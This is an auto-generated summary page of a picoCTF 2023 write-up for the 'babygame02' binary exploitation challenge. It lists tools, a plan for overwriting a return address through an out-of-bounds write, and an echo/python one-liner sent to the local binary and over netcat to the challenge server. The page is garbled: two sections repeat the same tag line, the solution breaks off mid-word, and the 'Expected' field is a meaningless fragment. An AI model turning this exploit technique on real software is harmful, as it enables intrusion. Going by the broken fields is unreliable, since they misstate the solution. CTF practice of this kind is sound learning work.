# babygame02

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A608A7532D728F1C`
> Repository: snwau/picoCTF-2023-Writeup
> Original path: Binary Exploitation/babygame02/babygame02.md
> Source: https://github.com/snwau/picoCTF-2023-Writeup/blob/a0564b2c6a2df9d4aee70d9b635f44655a367300/Binary%20Exploitation/babygame02/babygame02.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

200 points Category: Binary Exploitation Tags : #writewhatwhere #bufferunderflow #returnaddress #outofbounds #integermath

## Concept

200 points Category: Binary Exploitation Tags : #writewhatwhere #bufferunderflow #returnaddress #outofbounds #integermath

## Objective

Reproduce the documented solution for babygame02 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

netcat, python, pwntools, gdb, checksec, ghidra

## Phases

### exploitation: Solution

Plan of attack : 1. set the player_title character to the last byte of win() return address, using the l command 2. move player into the target position on the x-axis, from the starting position of 4 3. move player into position on the y-axis from starting position of 4, underflowing at y_pos = -1 Final exploit : echo -e $(python3 -c 'print("lp" + "d"*(51-4) + "w"*5)') | ./game echo -e $(python3 -c 'print("lp" + "d"*(51-4) + "w"*5)') | nc saturn.picoctf.net 52597 Had to run a few times on the re

**Expected:** return address, using the l command 2.

## Source

- Repository: `snwau/picoCTF-2023-Writeup`
- Path: `Binary Exploitation/babygame02/babygame02.md`
- Commit: `a0564b2c6a2df9d4aee70d9b635f44655a367300`
- URL: https://github.com/snwau/picoCTF-2023-Writeup/blob/a0564b2c6a2df9d4aee70d9b635f44655a367300/Binary%20Exploitation/babygame02/babygame02.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
